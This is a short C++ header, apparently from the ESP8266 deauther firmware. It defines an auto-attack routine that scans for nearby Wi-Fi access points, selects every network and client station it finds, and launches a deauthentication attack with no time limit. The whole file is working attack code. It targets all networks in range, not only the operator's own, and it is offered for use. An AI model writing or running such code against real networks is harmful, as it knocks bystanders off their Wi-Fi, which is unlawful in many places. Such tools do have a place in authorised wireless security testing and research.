/* This software is licensed under the MIT License: https://github.com/spacehuhntech/esp8266_deauther */

#pragma once

#include "Scan.h"
#include "Attack.h"
#include "settings.h"
#include "led.h"

extern Scan scan;
extern Attack attack;
extern Stations stations;
extern Accesspoints accesspoints;

namespace autoattack {
    void start() {
        // Stop any ongoing scan or attack
        scan.stop();
        attack.stop();

        // Start scanning for APs for 15 seconds
        // This is a blocking call, so the code will wait here
        WiFi.scanNetworks(false, false); 

        int apCount = WiFi.scanComplete();

        if (apCount > 0) {
            // Add all found APs to our list
            for (int i = 0; i < apCount; i++) {
                accesspoints.add(i, false);
            }
            accesspoints.sort();
            
            // Select all access points and stations for the attack
            accesspoints.selectAll();
            stations.selectAll();

            // Start deauth attack with infinite timeout
            attack.start(false, true, false, false, true, 0);
        }
    }
}